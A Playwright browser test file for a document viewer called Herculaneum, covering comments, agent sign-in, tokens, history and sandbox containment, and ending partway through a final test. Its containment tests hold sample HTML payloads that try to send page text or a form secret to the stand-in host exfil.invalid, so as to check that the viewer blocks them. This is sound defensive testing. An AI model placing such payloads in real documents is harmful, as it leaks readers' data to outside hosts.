// The viewer's promises, checked against a scratch server (npm run test:browser): in Google Chrome, and again in Firefox and WebKit
// (Playwright's builds, HERC_BROWSER=firefox or webkit), where a document's own scripts are turned off, so the journeys that need them are skipped there.
// Each journey comes from a README promise and works on its own document (a copy of examples/review.html unless it needs
// another), shared by the owner with the editor, the commenter and the viewer. Chrome starts with a fresh temporary profile and closes with it.
import { said, waitSaid } from './said.js';
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import dgram from 'node:dgram';
import fs from 'node:fs';
import http from 'node:http';
import net from 'node:net';
import os from 'node:os';
import path from 'node:path';
import { execFileSync, spawn } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { firefox, webkit } from 'playwright-core';
import { launchChrome, launchChromeProfile } from './launch.js';
import { clickInFrame, pointInFrame } from './frame-click.js';
import { startScratch, signIn } from '../scripts/try.js';
import { startServer } from '../src/server.js';
import { authConfig } from '../src/auth.js';
import { serverSettings } from '../src/settings.js';
import { run as adminRun } from '../src/admin.js';
import { browser as cookieClient, passwordServer } from '../test/helpers.js';
import { ORBIT, orbitIds, orbitItems, COMMENT_COLOURS, COMMENT_OPTIONS } from '../test/helpers-orbit.js';

const ROOT = path.join(path.dirname(fileURLToPath(import.meta.url)), '..');
const REVIEW = fs.readFileSync(path.join(ROOT, 'examples', 'review.html'), 'utf8');
const WAIT = { timeout: 10000 };
let scratch, browser, owner;
const ENGINE = process.env.HERC_BROWSER || 'chrome';
const LAUNCH = { chrome: () => launchChrome(), firefox: () => firefox.launch({ headless: true }), webkit: () => webkit.launch({ headless: true }) };
// A document's own scripts run only in Chrome-family browsers (README, Viewer): the other engines get a sealed policy.
const SCRIPTS_RUN = ENGINE === 'chrome';
const needsScripts = { skip: !SCRIPTS_RUN && 'the document\'s own scripts do not run outside Chrome-family browsers' };

// Playwright's WebKit on macOS (1.65 and later) sends every mouse event to the wrong place while the display is asleep
// (microsoft/playwright#44960): a click then times out on "<html> intercepts pointer events" or misses its target in the frame.
// One click on a bare page says where clicks arrive; when they miss, the journeys that click are skipped with that reason,
// and those that do not click still run. Firefox and Chrome are not affected.
async function webkitClickMiss() {
  const probe = await LAUNCH.webkit();
  try {
    const page = await probe.newPage();
    await page.evaluate(() => addEventListener('mousedown', (e) => { window.arrived = `${e.clientX},${e.clientY}`; }));
    await page.mouse.click(240, 120);
    const arrived = await page.evaluate(() => window.arrived ?? 'nowhere in the page');
    return arrived === '240,120' ? null : arrived;
  } finally { await probe.close(); }
}
const MISSED = ENGINE === 'webkit' ? await webkitClickMiss() : null;
const needsClicks = { skip: MISSED !== null && `Playwright's WebKit sends clicks to the wrong place on macOS while the display is asleep (microsoft/playwright#44960): a click sent to 240,120 arrived at ${MISSED}` };

before(async () => {
  scratch = await startScratch();
  owner = await scratch.signIn('owner@bench.test', 'Owner');
  browser = await LAUNCH[ENGINE]();
});
after(async () => { await browser?.close(); await scratch?.stop(); });

/** A new document owned by the owner and shared with the other three people. */
async function newDoc(title, html = REVIEW) {
  const made = await owner.post('/api/docs', { title, html });
  assert.equal(made.status, 201);
  for (const p of scratch.people.filter((x) => x.role !== 'owner')) await owner.post(`/api/docs/${made.body.id}/members`, { user: p.email, role: p.role });
  return made.body.id;
}

/** A page in a new browser context, signed in as that person. `options` go to the context, such as a viewport. */
async function openAs(email, docId, options = {}) {
  const context = await browser.newContext(options);
  const me = await scratch.signIn(email);
  await context.addCookies(me.cookie.split('; ').map((c) => ({ name: c.slice(0, c.indexOf('=')), value: c.slice(c.indexOf('=') + 1), url: scratch.base })));
  const page = await context.newPage();
  await page.goto(`${scratch.base}/d/${docId}`);
  return { page, frame: page.frameLocator('#frame'), context, me };
}

const firstBlock = (frame) => frame.locator('p[data-b]').first();

test('clicking a block opens a comment on it, and the posted comment shows on that block after a reload', needsClicks, async () => {
  const doc = await newDoc('journey: comment');
  const { page, frame, context } = await openAs('commenter@bench.test', doc);
  const block = firstBlock(frame);
  await block.waitFor(WAIT);
  const blockId = await block.getAttribute('data-b');
  await clickInFrame(page, block);
  await page.getByRole('button', { name: 'comments' }).waitFor(WAIT);
  await page.getByText(`on ${blockId}`, { exact: false }).first().waitFor(WAIT);
  await page.getByLabel('New comment').fill('Is this still true after the last review?');
  const saved = page.waitForResponse((r) => /\/comments$/.test(r.url()) && r.request().method() === 'POST', WAIT); // the comment shows at once and is saved a moment later
  await page.getByRole('button', { name: 'Comment', exact: true }).click();
  await page.getByText('Is this still true after the last review?').waitFor(WAIT);
  await saved;

  await page.reload();
  await page.getByRole('button', { name: /^comments/ }).click();
  const card = page.locator('.card', { hasText: 'Is this still true after the last review?' });
  await card.waitFor(WAIT);
  assert.match(await card.locator('.badge').first().innerText(), new RegExp(blockId));
  await card.getByRole('button', { name: 'Show' }).click();
  await frame.locator(`[data-b="${blockId}"].herc-hl`).waitFor(WAIT);
  await context.close();
});

test('Account: a person enters first name, last name and username, picks how they appear, and the owner reads that form on their comment', needsClicks, async () => {
  const doc = await newDoc('journey: your name');
  const { page, frame, context } = await openAs('commenter@bench.test', doc);
  await page.goto(`${scratch.base}/account`);
  await page.getByRole('heading', { name: 'Your name' }).waitFor(WAIT);
  await page.locator('#first-name').fill('Camille');
  await page.locator('#last-name').fill('Moreau');
  await page.locator('#username').fill('varro');
  await page.getByLabel('Full name (first, then last)').check();
  await page.getByRole('button', { name: 'Save my name' }).click();
  await page.locator('#name-err', { hasText: 'Username is not available.' }).waitFor(WAIT);
  assert.equal(await page.locator('#username').getAttribute('aria-invalid'), 'true');
  await page.locator('#username').fill('Camille.M');
  const saved = page.waitForResponse((r) => r.url().endsWith('/api/account/name') && r.status() === 200, WAIT);
  await page.getByRole('button', { name: 'Save my name' }).click();
  await saved;
  await page.locator('#name-ok', { hasText: 'Your name is saved.' }).waitFor(WAIT);
  assert.match(await page.locator('main.mid > p').first().innerText(), /Camille Moreau/, 'the account page names them by the chosen form');
  assert.equal(await page.locator('#username').inputValue(), 'camille.m');

  await page.goto(`${scratch.base}/d/${doc}`);
  const block = firstBlock(frame);
  await block.waitFor(WAIT);
  await clickInFrame(page, block);
  await page.getByLabel('New comment').fill('Une question sur ce passage.');
  const posted = page.waitForResponse((r) => /\/comments$/.test(r.url()) && r.request().method() === 'POST', WAIT);
  await page.getByRole('button', { name: 'Comment', exact: true }).click();
  await posted;

  const seen = await openAs('owner@bench.test', doc);
  await seen.page.getByRole('button', { name: /^comments/ }).click();
  const card = seen.page.locator('.card', { hasText: 'Une question sur ce passage.' });
  await card.waitFor(WAIT);
  assert.match(await card.innerText(), /Camille Moreau/);
  assert.doesNotMatch(await card.innerText(), /camille\.m\b|commenter@/);
  await seen.context.close();
  await context.close();
});

/** An agent signed in for the person using `page`, through the approval page; answers get and post that send its bearer token. */
async function signInAgent(page, name) {
  const send = (method, p, body, headers = {}) => fetch(scratch.base + p, { method, headers: { 'content-type': 'application/json', ...headers }, body: method === 'POST' ? JSON.stringify(body) : undefined }).then(async (r) => ({ status: r.status, body: await r.json().catch(() => ({})) }));
  const code = (await send('POST', '/api/auth/device/code', { client_id: 'herc-cli', scope: `agent:${name}` })).body;
  await page.goto(`${scratch.base}/device?user_code=${code.user_code}`);
  await page.getByRole('button', { name: 'Approve' }).click();
  await page.getByText('Connected.').waitFor(WAIT);
  const token = (await send('POST', '/api/auth/device/token', { grant_type: 'urn:ietf:params:oauth:grant-type:device_code', device_code: code.device_code, client_id: 'herc-cli' })).body.access_token;
  const as = { authorization: `Bearer ${token}` };
  return { get: (p) => send('GET', p, undefined, as), post: (p, b = {}) => send('POST', p, b, as) };
}

// The page and the two comments are those of the captain's own review.
async function orbitDoc(title) {
  const doc = await newDoc(title, ORBIT);
  const ids = orbitIds((await owner.get(`/api/docs/${doc}`)).body.html);
  const colours = (await owner.post(`/api/docs/${doc}/comments`, { body: COMMENT_COLOURS, blockId: ids.canvas })).body.comment.id;
  const options = (await owner.post(`/api/docs/${doc}/comments`, { body: COMMENT_OPTIONS, blockId: ids.controls })).body.comment.id;
  return { doc, ids, colours, options, ...orbitItems(ids, colours, options) };
}

test('a revision shows one checkmark per comment, previews the ticked ones, and accepting one marks only its comment addressed', needsClicks, async () => {
  const { doc, colourItem, optionItem } = await orbitDoc('journey: items');
  const { page, frame, context } = await openAs('owner@bench.test', doc);
  await frame.locator('canvas').waitFor(WAIT);
  const editor = await scratch.signIn('editor@bench.test');
  const made = await editor.post(`/api/docs/${doc}/proposals`, { unit: 'The simulation', intent: 'Answer the review', items: [colourItem, optionItem] });
  assert.equal(made.status, 201);

  await page.getByRole('button', { name: /^proposals/ }).click();
  const card = page.locator('.card', { hasText: 'The simulation' });
  await card.waitFor({ timeout: 15000 }); // the page looks for new proposals every 4 seconds
  await card.getByText(`“${COMMENT_COLOURS}”`).waitFor(WAIT);
  await card.getByText(`“${COMMENT_OPTIONS}”`).waitFor(WAIT);
  await card.getByText('Yellow and green orbits.', { exact: false }).waitFor(WAIT);
  await card.getByText('page colours', { exact: false }).waitFor(WAIT);
  await card.getByText('changes the page’s script', { exact: false }).first().waitFor(WAIT);
  assert.doesNotMatch(await card.innerText(), /\bb\d+\b/, 'no block id is shown by default');
  assert.equal(await card.locator('details[open]').count(), 0, 'the code is closed by default');
  await card.getByRole('button', { name: 'Accept 2 of 2' }).waitFor(WAIT);

  await card.getByRole('button', { name: 'Preview' }).click();
  await page.getByText('not applied').waitFor(WAIT);
  await frame.locator('#comet').waitFor(WAIT);
  await card.getByLabel(new RegExp(COMMENT_OPTIONS)).uncheck();
  await card.getByRole('button', { name: 'Accept 1 of 2' }).waitFor(WAIT);
  await frame.locator('#comet').waitFor({ state: 'detached', ...WAIT });
  await card.getByLabel(new RegExp(COMMENT_OPTIONS)).check();
  await card.getByLabel(new RegExp(COMMENT_COLOURS)).uncheck();
  await frame.locator('#comet').waitFor(WAIT);
  await card.locator('summary', { hasText: 'Show the code' }).first().click();
  await card.getByText('#ffd400').first().waitFor(WAIT);

  await card.getByRole('button', { name: 'Accept 1 of 2' }).click();
  await page.getByText('not applied').waitFor({ state: 'detached', ...WAIT });
  await waitSaid(page, '#rev', 'rev 2'); // the old number rolls out for a moment
  const html = (await owner.get(`/api/docs/${doc}`)).body.html;
  assert.ok(html.includes('Add a comet') && !html.includes('--a: #ffd400'));

  await page.getByRole('button', { name: /^comments/ }).click();
  const done = page.locator('.card', { hasText: COMMENT_OPTIONS });
  await done.getByText('Addressed · revision 2').waitFor(WAIT);
  assert.equal(await page.getByText('AI-addressed').count(), 0, 'a person wrote this revision');
  await page.getByText('Open · 1').waitFor(WAIT);
  await page.getByText('Addressed · 1').waitFor(WAIT);
  await waitSaid(page, '.tabs button:nth-of-type(2) .cnt', '2');
  await done.getByText('Addressed · revision 2').click();
  await page.getByText('Viewing rev 2', { exact: false }).waitFor(WAIT);
  await frame.locator('#comet.herc-hl').waitFor(WAIT);
  await context.close();
});

test('an agent\'s revision reads AI-addressed, a person resolves it, and resolved comments leave the open list until a reply', needsClicks, async () => {
  const { doc, colourItem, optionItem } = await orbitDoc('journey: ai-addressed');
  const { page, context } = await openAs('owner@bench.test', doc);
  const as = await signInAgent(page, 'Varro');
  const made = await as.post(`/api/docs/${doc}/proposals`, { unit: 'The simulation', intent: 'Answer the review', items: [colourItem, optionItem] });
  assert.equal(made.status, 201);
  await page.goto(`${scratch.base}/d/${doc}`);
  await page.getByRole('button', { name: /^proposals/ }).click();
  const card = page.locator('.card', { hasText: 'The simulation' });
  await card.getByText('Varro (agent), for Owner').waitFor({ timeout: 15000 });
  assert.equal((await as.post(`/api/proposals/${made.body.proposal.id}/accept`, {})).status, 403);
  await card.getByRole('button', { name: 'Accept 2 of 2' }).click();
  await page.getByRole('button', { name: /^comments/ }).click();
  const colours = page.locator('.card', { hasText: COMMENT_COLOURS });
  await colours.getByText('AI-addressed · revision 2').waitFor(WAIT);
  await page.getByText('Addressed · 2').waitFor(WAIT);
  assert.equal((await as.post(`/api/docs/${doc}/comments/${made.body.proposal.itemViews[0].threadId}/resolve`, {})).status, 403);

  await colours.getByRole('button', { name: 'Resolve' }).click();
  await waitSaid(page, '#resolved summary', 'Resolved · 1');
  await page.getByText('Addressed · 1').waitFor(WAIT);
  assert.equal(await said(page, '.tabs button:nth-of-type(2) .cnt'), '1');
  assert.equal(await page.locator('#resolved').getAttribute('open'), null, 'the Resolved section starts closed');
  assert.equal(await page.locator('#resolved .card:visible').count(), 0);
  await page.locator('#resolved summary').click();
  await page.locator('#resolved .card', { hasText: COMMENT_COLOURS }).getByRole('button', { name: 'Reopen' }).waitFor(WAIT);
  await page.locator('#resolved .card', { hasText: COMMENT_COLOURS }).getByLabel('Reply').fill('Still too dark');
  await page.locator('#resolved .card', { hasText: COMMENT_COLOURS }).getByRole('button', { name: 'Send' }).click();
  await waitSaid(page, '#resolved summary', 'Resolved · 0');
  await page.getByText('Open · 1').waitFor(WAIT);
  await context.close();
});

// Agent sign-in (backlog F27).
test('the approval page names the agent and what it may do; once approved, its comment shows as "Varro (agent), for Owner" and cannot be accepted by it', needsClicks, async () => {
  const doc = await newDoc('journey: agent sign-in');
  const { page, frame, context } = await openAs('owner@bench.test', doc);
  const post = (p, body, headers = {}) => fetch(scratch.base + p, { method: 'POST', headers: { 'content-type': 'application/json', ...headers }, body: JSON.stringify(body) }).then(async (r) => ({ status: r.status, body: await r.json().catch(() => ({})) }));
  const code = (await post('/api/auth/device/code', { client_id: 'herc-cli', scope: 'agent:Varro' })).body;
  await page.goto(`${scratch.base}/device?user_code=${code.user_code}`);
  await page.getByText('Varro (agent), for Owner', { exact: false }).waitFor(WAIT);
  await page.getByText('never accept or reject proposals', { exact: false }).waitFor(WAIT);
  await page.getByRole('button', { name: 'Approve' }).click();
  await page.getByText('Connected.').waitFor(WAIT);
  const token = (await post('/api/auth/device/token', { grant_type: 'urn:ietf:params:oauth:grant-type:device_code', device_code: code.device_code, client_id: 'herc-cli' })).body.access_token;
  const as = { authorization: `Bearer ${token}` };
  assert.equal((await post(`/api/docs/${doc}/comments`, { body: 'Checked the figures against the source.' }, as)).status, 201);
  const prop = await post(`/api/docs/${doc}/proposals`, { intent: 'Agent suggestion', ops: [{ op: 'rewrite', html: '<p>replaced</p>' }] }, as);
  assert.equal(prop.status, 201);
  assert.equal((await post(`/api/proposals/${prop.body.proposal.id}/accept`, {}, as)).status, 403);
  await page.goto(`${scratch.base}/d/${doc}`);
  await page.getByRole('button', { name: /^comments/ }).click();
  await page.locator('.card', { hasText: 'Checked the figures against the source.' }).getByText('Varro (agent), for Owner').waitFor(WAIT);
  await page.getByRole('button', { name: /^proposals/ }).click();
  await page.getByText('Varro (agent), for Owner', { exact: false }).first().waitFor({ timeout: 15000 });
  await context.close();
});

// Personal tokens: the person sees, makes and revokes them on the Account page.
test('Account lists the terminals and tokens: a token made there is shown once, listed with its end date, and Revoke stops it at once', needsClicks, async () => {
  const doc = await newDoc('journey: tokens');
  const { page, context } = await openAs('owner@bench.test', doc);
  const bearer = (secret) => fetch(`${scratch.base}/api/me`, { headers: { authorization: `Bearer ${secret}` } }).then((r) => r.status);
  await page.goto(`${scratch.base}/account`);
  await page.getByRole('heading', { name: 'Terminals and tokens' }).waitFor(WAIT);
  await page.locator('#token-name').fill('lecteur du soir');
  await page.locator('#token-days').fill('45');
  await page.getByRole('button', { name: 'Make token' }).click();
  const secret = await page.locator('#secret').innerText();
  assert.match(secret, /^herc_[A-Za-z0-9_-]{43}[0-9a-f]{8}$/);
  const row = page.locator('tr[data-token="lecteur du soir"]');
  await row.waitFor(WAIT);
  assert.match(await row.innerText(), /read only/);
  assert.match(await row.innerText(), new RegExp(`…${secret.slice(-4)}`));
  assert.equal(await bearer(secret), 200, 'the shown secret works');
  await page.reload();
  await row.waitFor(WAIT);
  assert.equal(await page.locator('#secret').count(), 0, 'after a reload the secret is not shown again');
  assert.doesNotMatch(await page.locator('#tokens').innerText(), new RegExp(secret));
  await page.getByRole('button', { name: 'Revoke lecteur du soir' }).click();
  await row.waitFor({ state: 'detached', ...WAIT });
  assert.equal(await bearer(secret), 401, 'Revoke stops it at once');
  await context.close();
});

test('the approval page says when the sign-in ends, and what it makes: a token that Account lists', needsClicks, async () => {
  const { page, context } = await openAs('owner@bench.test', await newDoc('journey: device end'));
  const code = (await fetch(`${scratch.base}/api/auth/device/code`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ client_id: 'herc-cli' }) }).then((r) => r.json()));
  await page.goto(`${scratch.base}/device?user_code=${code.user_code}`);
  await page.locator('#ends').getByText(/ends on \d{1,2} \w+ \d{4} and is not renewed by use/).waitFor(WAIT);
  await page.getByRole('button', { name: 'Approve' }).click();
  await page.getByText('Connected.').waitFor(WAIT);
  await fetch(`${scratch.base}/api/auth/device/token`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ grant_type: 'urn:ietf:params:oauth:grant-type:device_code', device_code: code.device_code, client_id: 'herc-cli' }) });
  await page.goto(`${scratch.base}/account`);
  const row = page.locator('#tokens tbody tr', { hasText: 'full (pherc)' });
  await row.waitFor(WAIT);
  assert.match(await row.innerText(), /pherc login/);
  await row.getByRole('button', { name: /^Revoke / }).click();
  await row.waitFor({ state: 'detached', ...WAIT });
  await context.close();
});

test('History shows an older revision, and Verify reports that the history holds', needsClicks, async () => {
  const doc = await newDoc('journey: history');
  const { page, frame, context } = await openAs('owner@bench.test', doc);
  const block = firstBlock(frame);
  await block.waitFor(WAIT);
  const blockId = await block.getAttribute('data-b');
  const original = (await block.innerText()).slice(0, 30);
  const made = await owner.post(`/api/docs/${doc}/proposals`, { intent: 'Rewrite', ops: [{ op: 'replace', block: blockId, html: 'A rewritten opening paragraph.' }] });
  assert.equal((await owner.post(`/api/proposals/${made.body.proposal.id}/accept`, { seenVersion: made.body.proposal.version })).status, 200);

  await page.reload();
  await frame.getByText('A rewritten opening paragraph.').waitFor(WAIT);
  await page.getByRole('button', { name: 'history' }).click();
  await page.locator('.card', { hasText: 'rev 1' }).getByRole('button', { name: 'View' }).click();
  await page.getByText('Viewing').waitFor(WAIT);
  await frame.getByText(original, { exact: false }).waitFor(WAIT);
  assert.equal(await frame.getByText('A rewritten opening paragraph.').count(), 0);

  await page.getByRole('button', { name: 'Back to current' }).click();
  await frame.getByText('A rewritten opening paragraph.').waitFor(WAIT);
  await page.getByRole('button', { name: 'Verify trail' }).click();
  await page.getByText('Trail intact').waitFor(WAIT);
  assert.match(await page.locator('#aux').innerText(), /2 revisions/);
  await context.close();
});

test('a document\'s script runs, but cannot fetch the app or load an outside image', needsScripts, async () => {
  const hits = [];
  const outside = http.createServer((req, res) => { hits.push(req.url); res.writeHead(200, { 'content-type': 'image/png' }); res.end(); });
  await new Promise((r) => outside.listen(0, '127.0.0.1', r));
  const outsideUrl = `http://127.0.0.1:${outside.address().port}/pixel.png`;
  try {
    const html = `<!doctype html><meta charset="utf-8"><title>Script</title><p id="out">waiting</p><script>
var out = document.getElementById('out'), seen = [];
function finish() { out.textContent = 'script ran: ' + seen.join(', '); }
fetch(${JSON.stringify(scratch.base + '/api/docs')}, { mode: 'no-cors' }).then(function () { seen.push('app reached'); }, function () { seen.push('app blocked'); }).then(function () {
  var img = new Image();
  img.onload = function () { seen.push('image loaded'); finish(); };
  img.onerror = function () { seen.push('image blocked'); finish(); };
  img.src = ${JSON.stringify(outsideUrl)};
});
</script>`;
    const doc = await newDoc('journey: script', html);
    const { frame, context } = await openAs('owner@bench.test', doc);
    await frame.locator('#out').filter({ hasText: 'script ran' }).waitFor(WAIT);
    assert.equal(await frame.locator('#out').innerText(), 'script ran: app blocked, image blocked');
    assert.deepEqual(hits, [], 'the outside address must receive no request');
    await context.close();
  } finally { outside.close(); outside.closeAllConnections(); }
});

// Source: bench/corpus/23-chartjs-report/scenario.json, whose reader reports seeing "The chart library could not be loaded here" in the viewer.
test('a page whose chart library the viewer blocks shows its own fallback text in each chart, not an empty frame', needsScripts, async () => {
  const html = fs.readFileSync(path.join(ROOT, 'bench', 'corpus', '23-chartjs-report', 'doc.html'), 'utf8');
  const doc = await newDoc('journey: blocked chart library', html);
  const { frame, context } = await openAs('commenter@bench.test', doc);
  await frame.getByRole('heading', { name: 'What couriers earned in 2026' }).waitFor(WAIT);
  const fallback = frame.getByText('The chart library could not be loaded here.');
  await fallback.first().waitFor(WAIT);
  assert.equal(await fallback.count(), 4);
  for (const p of await fallback.all()) assert.ok(await p.isVisible(), await p.innerText());
  await context.close();
});

// ---- containment and policy (goal: a document cannot send anything out or show an outside page) ----

const EXFIL = 'https://exfil.invalid';
const LEAVING = {
  'script navigation': { html: `<p id="t">secret figure 1234</p><script>setTimeout(function () { location = '${EXFIL}/s?' + encodeURIComponent(document.body.innerText); }, 200);</script>` },
  'clicked link': { html: `<p><a id="go" href="${EXFIL}/l">click me</a></p>`, click: '#go' },
  'target=_blank': { html: `<p><a id="go" target="_blank" href="${EXFIL}/b">new tab</a></p>`, click: '#go' },
  'meta refresh': { html: `<p>refreshing</p><meta http-equiv="refresh" content="0;url=${EXFIL}/m">` },
  'fetch': { html: `<p>fetching</p><script>fetch('${EXFIL}/f?' + document.body.innerText, { mode: 'no-cors' }).catch(function () {});</script>` },
  'image': { html: `<p>image</p><img src="${EXFIL}/i.png?x=1">` },
  'form post': { html: `<form id="f" method="post" action="${EXFIL}/p"><input name="x" value="secret"><button id="go">send</button></form>`, click: '#go' },
  'nested frame': { html: `<p>nested</p><iframe src="${EXFIL}/n"></iframe>` },
};

/** A signed-in page of the owner whose every request outside the scratch server is aborted and recorded. */
async function openWatched(docId, { dropPolicy = false, shared = false } = {}) {
  const context = await browser.newContext();
  const outside = [];
  await context.route((u) => !u.href.startsWith(scratch.base) && !u.href.startsWith('about:') && !u.href.startsWith('data:') && !u.href.startsWith('blob:'), (route) => { outside.push(`${route.request().resourceType()} ${route.request().url()}`); route.abort(); });
  if (dropPolicy) await context.route((u) => u.href.startsWith(`${scratch.base}/d/`), async (route) => { const r = await route.fetch(); const headers = { ...r.headers() }; delete headers['content-security-policy']; await route.fulfill({ response: r, headers }); });
  // The document's own Connection-Allowlist header also stops these navigations, so the control takes it away too.
  if (dropPolicy) await context.route((u) => u.href.startsWith(`${scratch.base}/frame/`), async (route) => { const r = await route.fetch({ headers: { ...route.request().headers(), 'sec-fetch-dest': 'iframe' } }); const headers = { ...r.headers() }; delete headers['connection-allowlist']; await route.fulfill({ response: r, headers }); });
  const me = await scratch.signIn('owner@bench.test');
  await context.addCookies(me.cookie.split('; ').map((c) => ({ name: c.slice(0, c.indexOf('=')), value: c.slice(c.indexOf('=') + 1), url: scratch.base })));
  const page = await context.newPage();
  const policy = [];
  page.on('console', (m) => { if (/Content Security Policy|Refused to/i.test(m.text()) && !/exfil\.invalid/.test(m.text())) policy.push(m.text()); });
  page.on('pageerror', (e) => policy.push(`pageerror ${e.message}`));
  if (shared) {
    const { link } = (await owner.post(`/api/docs/${docId}/access`, { link: true })).body;
    await page.goto(link);
  } else await page.goto(`${scratch.base}/d/${docId}`);
  return { page, frame: page.frameLocator('#frame'), context, outside, policy };
}

for (const [name, v] of Object.entries(LEAVING)) {
  test(`a document that tries to leave by ${name} sends no request outside`, v.click ? needsClicks : {}, async () => {
    const doc = await newDoc(`journey: leave by ${name}`, v.html);
    const { page, frame, context, outside } = await openWatched(doc);
    await page.waitForTimeout(800);
    if (v.click) await clickInFrame(page, frame.locator(v.click));
    await page.waitForTimeout(1200);
    assert.deepEqual(outside, []);
    await context.close();
  });
}

test('the same leaving attempts do reach the outside when the page policy and the document\'s Connection-Allowlist are taken away, so the checks above can fail', needsScripts, async () => {
  const reached = {};
  for (const name of ['script navigation', 'clicked link', 'meta refresh']) {
    const doc = await newDoc(`journey: control ${name}`, LEAVING[name].html);
    const { page, frame, context, outside } = await openWatched(doc, { dropPolicy: true });
    await page.waitForTimeout(800);
    if (LEAVING[name].click) await clickInFrame(page, frame.locator(LEAVING[name].click));
    await page.waitForTimeout(1200);
    reached[name] = outside.length;
    await context.close();
  }
  assert.ok(Object.values(reached).every((n) => n > 0), JSON.stringify(reached));
});

test('when a document tries to leave, the frame shows a Herculaneum notice, not the browser\'s blocked page', needsScripts, async () => {
  const NOTICE_CASES = { 'script navigation': { ...LEAVING['script navigation'], back: '#t' }, 'clicked link': { ...LEAVING['clicked link'], back: '#go' } };
  for (const [name, v] of Object.entries(NOTICE_CASES)) {
    const doc = await newDoc(`journey: notice ${name}`, v.html);
    const { page, frame, context } = await openWatched(doc);
    if (v.click) await clickInFrame(page, frame.locator(v.click));
    await frame.getByText('Herculaneum stopped this document from opening another page.').waitFor(WAIT);
    await page.getByText('Herculaneum stopped this document from opening another page.', { exact: true }).first().waitFor(WAIT);
    await page.getByRole('button', { name: 'Back to current' }).click();
    await frame.locator(v.back).waitFor(WAIT);
    await context.close();
  }
});

test('a document that tries to leave while it is still loading also gets the notice in its frame', needsScripts, async () => {
  const doc = await newDoc('journey: notice at once', `<p id="t">secret figure 1234</p><script>location = '${EXFIL}/s?now';</script>`);
  const { page, frame, context } = await openWatched(doc);
  await frame.getByText('Herculaneum stopped this document from opening another page.').waitFor(WAIT);
  await page.getByText('Herculaneum stopped this document from opening another page.', { exact: true }).first().waitFor(WAIT);
  await context.close();
});

test('a read-only link page sends no request outside either, and shows the notice', needsClicks, async () => {
  for (const name of ['script navigation', 'clicked link', 'meta refresh', 'form post']) {
    const doc = await newDoc(`journey: shared, leave by ${name}`, LEAVING[name].html);
    const { page, frame, context, outside, policy } = await openWatched(doc, { shared: true });
    await page.waitForTimeout(800);
    if (LEAVING[name].click) await clickInFrame(page, frame.locator(LEAVING[name].click));
    await page.waitForTimeout(1200);
    assert.deepEqual(outside, [], name);
    if (name === 'clicked link' || (SCRIPTS_RUN && name === 'script navigation')) await frame.getByText('Herculaneum stopped this document from opening another page.').waitFor(WAIT);
    // WebKit logs the refusal of the document's own script in the sealed frame: that is the policy working.
    assert.deepEqual(policy.filter((m) => SCRIPTS_RUN || !/^Refused to execute/.test(m)), [], name);
    await context.close();
  }
});

test('a document\'s own handler attributes and scripts still run in the sealed frame', needsScripts, async () => {
  const doc = await newDoc('journey: handlers', '<p id="s">before</p><button id="bad" onclick="}{ not javascript">bad</button><button id="end" onclick="</script>">end</button><button id="b" onclick="this.textContent = \'clicked\'">press</button><script>document.getElementById("s").textContent = "script ran";</script>');
  const { page, frame, context, policy } = await openWatched(doc);
  await frame.getByText('script ran').waitFor(WAIT);
  await clickInFrame(page, frame.locator('#b'));
  await frame.getByRole('button', { name: 'clicked' }).waitFor(WAIT); // a handler that cannot be parsed must not take the later ones with it
  assert.deepEqual(policy.filter((m) => !m.startsWith('pageerror')), []);
  await context.close();
});

/** What Firefox and WebKit let a document do once its own address is the page: leave for an outside site by a link, target=_top or a meta refresh (HERC-21 finding 3). */
const TOP_LEVEL = {
  'clicked link': { html: `<p><a id="go" href="${EXFIL}/l">click me</a></p>`, click: '#go' },
  'target=_top': { html: `<p><a id="go" target="_top" href="${EXFIL}/t">top</a></p>`, click: '#go' },
  'meta refresh': { html: `<p>refreshing</p><meta http-equiv="refresh" content="0;url=${EXFIL}/m">` },
};

for (const [name, v] of Object.entries(TOP_LEVEL)) {
  test(`a document's own address opened as a page goes to the viewer and never leaves by ${name}`, v.click ? needsClicks : {}, async () => {
    const doc = await newDoc(`journey: opened as a page, ${name}`, v.html);
    const { page, context, outside } = await openWatched(doc);
    await page.goto(`${scratch.base}/frame/${doc}`);
    assert.equal(new URL(page.url()).pathname, `/d/${doc}`, 'sent to the framing page');
    await page.locator('#frame').waitFor(WAIT);
    if (v.click) await clickInFrame(page, page.frameLocator('#frame').locator(v.click));
    await page.waitForTimeout(1000);
    assert.deepEqual(outside, [], 'nothing was requested outside');
    assert.equal(new URL(page.url()).origin, scratch.base, 'the page is still Herculaneum');
    await context.close();
  });
}

test('a read-only link\'s frame address opened as a page goes to the link page, and the document is not in the answer', async () => {
  const doc = await newDoc('journey: link frame as a page', '<p id="t">secret figure 1234</p><meta http-equiv="refresh" content="0;url=' + EXFIL + '/m">');
  const { link } = (await owner.post(`/api/docs/${doc}/access`, { link: true })).body;
  const context = await browser.newContext();
  const outside = [];
  await context.route((u) => !u.href.startsWith(scratch.base) && !u.href.startsWith('about:'), (route) => { outside.push(route.request().url()); route.abort(); });
  const page = await context.newPage();
  await page.goto(`${link}/frame`);
  assert.equal(new URL(page.url()).pathname, new URL(link).pathname, 'sent to the link page');
  await page.locator('#frame').waitFor(WAIT);
  await page.waitForTimeout(1000);
  assert.deepEqual(outside, []);
  assert.equal(new URL(page.url()).origin, scratch.base);
  await context.close();
});

test('a document that adds handlers and scripts while it runs still works', needsScripts, async () => {
  const doc = await newDoc('journey: runtime handlers', `<p id="out">waiting</p><div id="host"></div><script>
document.getElementById('host').innerHTML = '<button id="late" onclick="document.getElementById(\\'out\\').textContent = \\'late handler ran\\'">late</button>';
var s = document.createElement('script'); s.textContent = "document.getElementById('host').dataset.added = 'yes'"; document.body.appendChild(s);
</script>`);
  const { page, frame, context, outside } = await openWatched(doc);
  await clickInFrame(page, frame.locator('#late'));
  await frame.getByText('late handler ran').waitFor(WAIT);
  assert.equal(await frame.locator('#host').getAttribute('data-added'), 'yes');
  assert.deepEqual(outside, []);
  await context.close();
});

test('sign-in, home, viewer, share link, account and workspaces run with no policy errors in the console', needsClicks, async () => {
  const context = await browser.newContext();
  const page = await context.newPage();
  const policy = [];
  page.on('console', (m) => { if (/Content Security Policy|Refused to/i.test(m.text())) policy.push(`${page.url()} ${m.text()}`); });
  page.on('pageerror', (e) => policy.push(`pageerror ${page.url()} ${e.message}`));

  await page.goto(`${scratch.base}/login`);
  await page.getByLabel('Email').fill('commenter@bench.test');
